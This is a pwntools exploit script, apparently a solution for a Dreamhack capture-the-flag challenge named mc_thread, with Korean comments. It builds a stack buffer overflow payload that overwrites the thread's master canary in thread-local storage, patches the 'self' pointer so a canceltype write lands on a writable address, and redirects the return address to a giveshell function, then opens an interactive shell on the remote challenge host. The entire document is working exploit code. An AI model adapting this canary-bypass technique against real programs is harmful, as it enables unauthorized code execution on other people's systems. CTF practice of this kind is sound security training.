#!/usr/bin/env python3
# Name: mc_thread.py
from pwn import *

# 64비트 아키텍처 명시
context(arch='amd64', os='linux')

# p = process('./mc_thread')
p = remote('host3.dreamhack.games', 9648)
elf = ELF('./mc_thread')

buffer_to_self = 0x920          # 버퍼 시작점부터 self까지의 거리
buffer_to_canary = 0x938        # 버퍼 시작점부터 마스터 카나리까지의 거리
canceltype_offset = 0x982       # self->canceltype 오프셋
target_rw_addr = 0x404800       # rw 권한이 있는 안전한 주소

# 페이로드 
# 앞부분: 일반적인 Stack Buffer Overflow 트리거 (giveshell 호출)
payload = b'A' * 264                    # 일반 카나리 전까지의 패딩
payload += p64(0x4141414141414141)      # 일반 카나리 (우리가 마스터 카나리를 0x4141...로 바꿀 것이므로 똑같이 맞춰준다)
payload += b'B' * 8                     # SFP (Saved Frame Pointer) 패딩
payload += p64(elf.symbols['giveshell']) # Return Address를 giveshell 주소로 변조

# 중간 패딩: 현재 페이로드 끝에서부터 self 포인터 직전까지 빈 공간을 채움
current_len = len(payload)
payload += b'C' * (buffer_to_self - current_len)

# 뒷부분: 마스터 카나리 및 self 변조 (SIGSEGV 우회)
payload += p64(target_rw_addr - canceltype_offset)  # self 변조 위치 (정확히 0x920 지점)
payload += b'C' * 0x10                              # self 끝에서 마스터 카나리 시작점까지의 패딩 (16바이트)
payload += p64(0x4141414141414141)                  # 마스터 카나리 값 변조 (정확히 0x938 지점)

# 데이터 전송
inp_sz = len(payload) 

p.sendlineafter(b'Size: ', str(inp_sz).encode())
p.sendafter(b'Data: ', payload)

p.interactive()